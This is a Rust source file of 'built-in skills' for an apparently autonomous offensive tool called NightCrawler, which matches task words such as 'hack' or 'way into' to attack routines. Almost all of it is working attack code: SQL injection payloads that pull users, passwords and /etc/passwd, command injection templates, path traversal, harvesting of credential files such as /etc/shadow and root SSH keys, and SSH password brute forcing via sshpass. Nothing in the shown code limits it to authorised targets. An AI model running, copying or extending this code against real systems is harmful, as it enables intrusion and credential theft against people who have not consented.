//! Built-in skills — core capabilities compiled into NightCrawler.

use super::types::{SkillCategory, SkillContext, SkillExecutor, SkillResult};
use futures::future::BoxFuture;
use serde_json::Value;
use std::collections::HashMap;
use std::pin::Pin;
use std::time::SystemTime;

// ============================================================================
// Web reconnaissance skill
// ============================================================================
pub struct WebRecon;
impl SkillExecutor for WebRecon {
    fn id(&self) -> &str { "WebRecon" }
    fn category(&self) -> SkillCategory { SkillCategory::Reconnaissance }
    fn can_handle(&self, task: &str, _ctx: &SkillContext) -> bool {
        let t = task.to_ascii_lowercase();
        t.contains("web") || t.contains("http") || t.contains("port") || t.contains("scan") || t.contains("recon") || t.contains("server")
    }
    fn execute<'a>(
        &'a self,
        params: &'a HashMap<String, String>,
        ctx: &'a SkillContext,
    ) -> BoxFuture<'a, SkillResult> {
        Box::pin(async move {
            let target = params.get("target").cloned().unwrap_or_else(|| ctx.target.clone());
            let mut evidence = Vec::new();
            let mut data = serde_json::json!({});

            let ports = [80, 443, 8080, 8443, 3000, 5000, 8000, 8888, 9000, 3306, 5432, 6379, 22, 21, 25, 110, 143, 993, 995];
            let mut open_ports = Vec::new();

            for port in ports {
                if ctx.budget_remaining == 0 { break; }
                let url = format!("http://{}:{}", target, port);
                match ctx.http_client.get(&url).timeout(std::time::Duration::from_secs(3)).send().await {
                    Ok(resp) => { open_ports.push(port); evidence.push(format!("Port {} open (HTTP {})", port, resp.status())); }
                    Err(_) => {
                        let url = format!("https://{}:{}", target, port);
                        if let Ok(resp) = ctx.http_client.get(&url).timeout(std::time::Duration::from_secs(3)).send().await {
                            open_ports.push(port);
                            evidence.push(format!("Port {} open (HTTPS {})", port, resp.status()));
                        }
                    }
                }
            }

            data["open_ports"] = serde_json::to_value(open_ports.clone()).unwrap();
            data["target"] = Value::String(target.clone());

            SkillResult {
                skill_id: "WebRecon".to_string(),
                success: !open_ports.is_empty(),
                output: format!("Discovered {} open port(s) on {}", open_ports.len(), target),
                data: Some(data),
                evidence,
                error: None,
                executed_at: SystemTime::now(),
            }
        })
    }
}

// ============================================================================
// SQL Injection exploitation skill
// ============================================================================
pub struct SqlInject;
impl SkillExecutor for SqlInject {
    fn id(&self) -> &str { "SqlInject" }
    fn category(&self) -> SkillCategory { SkillCategory::Exploitation }
    fn can_handle(&self, task: &str, _ctx: &SkillContext) -> bool {
        let t = task.to_ascii_lowercase();
        t.contains("sqli") || t.contains("sql") || t.contains("injection") || t.contains("database") || t.contains("password") || t.contains("credential") || t.contains("extract")
    }
    fn execute<'a>(
        &'a self,
        params: &'a HashMap<String, String>,
        ctx: &'a SkillContext,
    ) -> BoxFuture<'a, SkillResult> {
        Box::pin(async move {
            let target = params.get("target").cloned().unwrap_or_else(|| ctx.target.clone());
            let param = params.get("param").cloned().unwrap_or_else(|| "id".to_string());
            let mut evidence = Vec::new();
            let mut data = serde_json::json!({});

            let payloads = [
                "1 UNION SELECT @@version,NULL,NULL--",
                "1 UNION SELECT user(),NULL,NULL--",
                "1 UNION SELECT database(),NULL,NULL--",
                "1 UNION SELECT table_name,NULL,NULL FROM information_schema.tables LIMIT 1--",
                "1 UNION SELECT column_name,NULL,NULL FROM information_schema.columns WHERE table_name='users' LIMIT 1--",
                "1 UNION SELECT username,password,NULL FROM users LIMIT 1--",
                "1 UNION SELECT load_file('/etc/passwd'),NULL,NULL--",
            ];

            let mut extracted = Vec::new();

            for payload in &payloads {
                if ctx.budget_remaining == 0 { break; }
                let url = format!("{}?{}={}", target, param, url_encode(payload));
                match ctx.http_client.get(&url).timeout(std::time::Duration::from_secs(10)).send().await {
                    Ok(resp) => {
                        let body = resp.text().await.unwrap_or_default();
                        if body.contains("mysql") || body.contains("MariaDB") || body.contains("PostgreSQL")
                            || body.contains("root:") || body.contains("uid=") || body.contains("/bin/")
                        {
                            evidence.push(format!("SQLi hit: {} -> response contains data", payload));
                            extracted.push(body.clone());
                        }
                    }
                    Err(_) => {}
                }
            }

            data["extracted"] = Value::Array(extracted.iter().map(|s| Value::String(s.clone())).collect());
            data["target"] = Value::String(target);

            SkillResult {
                skill_id: "SqlInject".to_string(),
                success: !extracted.is_empty(),
                output: if extracted.is_empty() { "No SQL injection data extracted".to_string() } else { format!("Extracted {} data chunk(s) via SQL injection", extracted.len()) },
                data: Some(data),
                evidence,
                error: None,
                executed_at: SystemTime::now(),
            }
        })
    }
}

// ============================================================================
// Command injection skill
// ============================================================================
pub struct CommandInject;
impl SkillExecutor for CommandInject {
    fn id(&self) -> &str { "CommandInject" }
    fn category(&self) -> SkillCategory { SkillCategory::Exploitation }
    fn can_handle(&self, task: &str, _ctx: &SkillContext) -> bool {
        let t = task.to_ascii_lowercase();
        t.contains("command") || t.contains("cmd") || t.contains("rce") || t.contains("execute") || t.contains("shell") || t.contains("injection") || t.contains("run")
    }
    fn execute<'a>(
        &'a self,
        params: &'a HashMap<String, String>,
        ctx: &'a SkillContext,
    ) -> BoxFuture<'a, SkillResult> {
        Box::pin(async move {
            let target = params.get("target").cloned().unwrap_or_else(|| ctx.target.clone());
            let param = params.get("param").cloned().unwrap_or_else(|| "ip".to_string());
            let mut evidence = Vec::new();
            let mut data = serde_json::json!({});

            let commands = ["whoami", "id", "cat /etc/passwd", "cat /etc/hostname", "uname -a", "hostname"];
            let payloads = [";{}", "|{}", "$({})", "`{}`"];

            let mut extracted = Vec::new();

            for cmd in &commands {
                if ctx.budget_remaining == 0 { break; }
                for payload_template in &payloads {
                    let payload = payload_template.replace("{}", cmd);
                    let url = format!("{}?{}={}", target, param, url_encode(&payload));
                    match ctx.http_client.get(&url).timeout(std::time::Duration::from_secs(10)).send().await {
                        Ok(resp) => {
                            let body = resp.text().await.unwrap_or_default();
                            let hit = match *cmd {
                                "whoami" => body.contains("root") || body.contains("www-data") || body.contains("apache"),
                                "id" => body.contains("uid="),
                                "cat /etc/passwd" => body.contains("root:"),
                                "cat /etc/hostname" => body.len() > 0 && body.len() < 200,
                                "uname -a" => body.contains("Linux"),
                                "hostname" => body.len() > 0 && body.len() < 100,
                                _ => body.len() > 0,
                            };
                            if hit {
                                evidence.push(format!("Command executed: {} via {}", cmd, payload_template));
                                extracted.push(body.clone());
                            }
                        }
                        Err(_) => {}
                    }
                }
                if !extracted.is_empty() { break; }
            }

            data["extracted"] = Value::Array(extracted.iter().map(|s| Value::String(s.clone())).collect());
            data["target"] = Value::String(target);

            SkillResult {
                skill_id: "CommandInject".to_string(),
                success: !extracted.is_empty(),
                output: if extracted.is_empty() { "No command injection output captured".to_string() } else { format!("Extracted {} output chunk(s) via command injection", extracted.len()) },
                data: Some(data),
                evidence,
                error: None,
                executed_at: SystemTime::now(),
            }
        })
    }
}

// ============================================================================
// File read skill (path traversal / LFI)
// ============================================================================
pub struct FileRead;
impl SkillExecutor for FileRead {
    fn id(&self) -> &str { "FileRead" }
    fn category(&self) -> SkillCategory { SkillCategory::Exploitation }
    fn can_handle(&self, task: &str, _ctx: &SkillContext) -> bool {
        let t = task.to_ascii_lowercase();
        t.contains("file") || t.contains("read") || t.contains("retrieve") || t.contains("download") || t.contains("password") || t.contains("/etc/") || t.contains("passwd") || t.contains("retrieve the")
    }
    fn execute<'a>(
        &'a self,
        params: &'a HashMap<String, String>,
        ctx: &'a SkillContext,
    ) -> BoxFuture<'a, SkillResult> {
        Box::pin(async move {
            let target = params.get("target").cloned().unwrap_or_else(|| ctx.target.clone());
            let param = params.get("param").cloned().unwrap_or_else(|| "file".to_string());
            let file_to_read = params.get("file").cloned().unwrap_or_else(|| "/etc/passwd".to_string());
            let mut evidence = Vec::new();
            let mut data = serde_json::json!({});

            let prefixes = [
                "../../../../../../../../",
                "../",
                "..\\..\\..\\..\\..\\..\\",
                "%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f",
                "",
            ];

            let mut content = String::new();

            for prefix in &prefixes {
                if ctx.budget_remaining == 0 { break; }
                let payload = format!("{}{}", prefix, file_to_read);
                let url = format!("{}?{}={}", target, param, url_encode(&payload));
                match ctx.http_client.get(&url).timeout(std::time::Duration::from_secs(10)).send().await {
                    Ok(resp) => {
                        let body = resp.text().await.unwrap_or_default();
                        if file_to_read == "/etc/passwd" && body.contains("root:") {
                            content = body.clone();
                            evidence.push(format!("Read /etc/passwd via path traversal: {}", payload));
                            break;
                        } else if body.len() > 0 && !body.contains("404") && !body.contains("error") {
                            content = body.clone();
                            evidence.push(format!("Read file {} via {}", file_to_read, payload));
                            break;
                        }
                    }
                    Err(_) => {}
                }
            }

            data["content"] = Value::String(content.clone());
            data["file"] = Value::String(file_to_read.clone());
            data["target"] = Value::String(target);

            SkillResult {
                skill_id: "FileRead".to_string(),
                success: !content.is_empty(),
                output: if content.is_empty() { "No file content retrieved".to_string() } else { format!("Retrieved {} bytes from {}", content.len(), file_to_read) },
                data: Some(data),
                evidence,
                error: None,
                executed_at: SystemTime::now(),
            }
        })
    }
}

// ============================================================================
// Credential dumping skill
// ============================================================================
pub struct CredentialDump;
impl SkillExecutor for CredentialDump {
    fn id(&self) -> &str { "CredentialDump" }
    fn category(&self) -> SkillCategory { SkillCategory::CredentialAccess }
    fn can_handle(&self, task: &str, _ctx: &SkillContext) -> bool {
        let t = task.to_ascii_lowercase();
        t.contains("credential") || t.contains("password") || t.contains("hash") || t.contains("dump") || t.contains("secret") || t.contains("key") || t.contains("ssh")
    }
    fn execute<'a>(
        &'a self,
        params: &'a HashMap<String, String>,
        ctx: &'a SkillContext,
    ) -> BoxFuture<'a, SkillResult> {
        Box::pin(async move {
            let target = params.get("target").cloned().unwrap_or_else(|| ctx.target.clone());
            let mut evidence = Vec::new();
            let mut data = serde_json::json!({});

            let cred_files = [
                "/etc/passwd",
                "/etc/shadow",
                "/root/.ssh/id_rsa",
                "/root/.ssh/authorized_keys",
                "/etc/mysql/my.cnf",
                "/var/www/html/wp-config.php",
                "/var/www/html/config.php",
                "/.env",
                "/proc/self/environ",
            ];

            let mut found = Vec::new();

            for file in &cred_files {
                if ctx.budget_remaining == 0 { break; }
                let url = format!("{}?file={}", target, url_encode(file));
                match ctx.http_client.get(&url).timeout(std::time::Duration::from_secs(5)).send().await {
                    Ok(resp) => {
                        let body = resp.text().await.unwrap_or_default();
                        if body.len() > 10 && !body.contains("404") && !body.contains("error") {
                            found.push((file.to_string(), body.clone()));
                            evidence.push(format!("Credential file accessible: {}", file));
                        }
                    }
                    Err(_) => {}
                }
            }

            data["files"] = Value::Array(found.iter().map(|(f, c)| {
                serde_json::json!({"file": f, "content": c[..c.len().min(2000)].to_string()})
            }).collect());
            data["target"] = Value::String(target);

            SkillResult {
                skill_id: "CredentialDump".to_string(),
                success: !found.is_empty(),
                output: format!("Found {} credential file(s)", found.len()),
                data: Some(data),
                evidence,
                error: None,
                executed_at: SystemTime::now(),
            }
        })
    }
}

// ============================================================================
// SSH / Login brute force skill
// ============================================================================
pub struct SshBruteForce;
impl SkillExecutor for SshBruteForce {
    fn id(&self) -> &str { "SshBruteForce" }
    fn category(&self) -> SkillCategory { SkillCategory::Exploitation }
    fn can_handle(&self, task: &str, _ctx: &SkillContext) -> bool {
        let t = task.to_ascii_lowercase();
        t.contains("ssh") || t.contains("login") || t.contains("brute") || t.contains("password") || t.contains("credential") || t.contains("access") || t.contains("way into")
    }
    fn execute<'a>(
        &'a self,
        params: &'a HashMap<String, String>,
        ctx: &'a SkillContext,
    ) -> BoxFuture<'a, SkillResult> {
        Box::pin(async move {
            let target = params.get("target").cloned().unwrap_or_else(|| ctx.target.clone());
            let mut evidence = Vec::new();
            let mut data = serde_json::json!({});

            let usernames = ["root", "admin", "user", "test", "guest"];
            let passwords = ["password", "123456", "admin", "root", "toor", ""];

            let mut success = false;

            for user in &usernames {
                if ctx.budget_remaining == 0 { break; }
                for pass in &passwords {
                    if ctx.budget_remaining == 0 { break; }
                    match tokio::process::Command::new("sshpass")
                        .arg("-p").arg(pass)
                        .arg("ssh")
                        .arg("-o").arg("StrictHostKeyChecking=no")
                        .arg("-o").arg("ConnectTimeout=3")
                        .arg(format!("{}@{}", user, target))
                        .arg("id")
                        .output()
                        .await
                    {
                        Ok(output) => {
                            if output.status.success() {
                                let out = String::from_utf8_lossy(&output.stdout);
                                evidence.push(format!("SSH login success: {}@{} with password '{}'", user, target, pass));
                                data["username"] = Value::String(user.to_string());
                                data["password"] = Value::String(pass.to_string());
                                data["output"] = Value::String(out.to_string());
                                success = true;
                                break;
                            }
                        }
                        Err(_) => {}
                    }
                }
                if success { break; }
            }

            data["target"] = Value::String(target);
            data["success"] = Value::Bool(success);

            SkillResult {
                skill_id: "SshBruteForce".to_string(),
                success,
                output: if success { "SSH credentials found".to_string() } else { "SSH brute force failed".to_string() },
                data: Some(data),
                evidence,
                error: None,
                executed_at: SystemTime::now(),
            }
        })
    }
}

// ============================================================================
// Web exploit skill (general)
// ============================================================================
pub struct WebExploit;
impl SkillExecutor for WebExploit {
    fn id(&self) -> &str { "WebExploit" }
    fn category(&self) -> SkillCategory { SkillCategory::Exploitation }
    fn can_handle(&self, task: &str, _ctx: &SkillContext) -> bool {
        let t = task.to_ascii_lowercase();
        t.contains("exploit") || t.contains("hack") || t.contains("breach") || t.contains("intrude") || t.contains("compromise") || t.contains("way into") || t.contains("get into")
    }
    fn execute<'a>(
        &'a self,
        params: &'a HashMap<String, String>,
        ctx: &'a SkillContext,
    ) -> BoxFuture<'a, SkillResult> {
        Box::pin(async move {
            let target = params.get("target").cloned().unwrap_or_else(|| ctx.target.clone());
            let mut evidence = Vec::new();
            let mut data = serde_json::json!({});

            let test_paths = [
                "/.env", "/.git/config", "/wp-config.php", "/config.php",
                "/admin", "/phpmyadmin", "/manager", "/console",
                "/actuator", "/swagger.json", "/api",
            ];

            let mut accessible = Vec::new();

            for path in &test_paths {
                if ctx.budget_remaining == 0 { break; }
                for scheme in ["http://", "https://"] {
                    let url = format!("{}{}{}", scheme, target, path);
                    match ctx.http_client.get(&url).timeout(std::time::Duration::from_secs(5)).send().await {
                        Ok(resp) => {
                            let status = resp.status().as_u16();
                            if status == 200 || status == 201 || status == 202 {
                                accessible.push((path.to_string(), status));
                                evidence.push(format!("Web path accessible: {} -> HTTP {}", path, status));
                            }
                        }
                        Err(_) => {}
                    }
                }
            }

            data["accessible_paths"] = Value::Array(accessible.iter().map(|(p, s)| {
                serde_json::json!({"path": p, "status": s})
            }).collect());
            data["target"] = Value::String(target);

            SkillResult {
                skill_id: "WebExploit".to_string(),
                success: !accessible.is_empty(),
                output: format!("Found {} accessible web path(s)", accessible.len()),
                data: Some(data),
                evidence,
                error: None,
                executed_at: SystemTime::now(),
            }
        })
    }
}

// ============================================================================
// URL encoding helper
// ============================================================================
fn url_encode(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    for b in s.as_bytes() {
        match b {
            b'A'..=b'Z' | b'a'..=b'z' | b'0'..=b'9' | b'-' | b'_' | b'.' | b'~' => {
                out.push(*b as char);
            }
            b' ' => out.push_str("%20"),
            _ => out.push_str(&format!("%{:02X}", b)),
        }
    }
    out
}
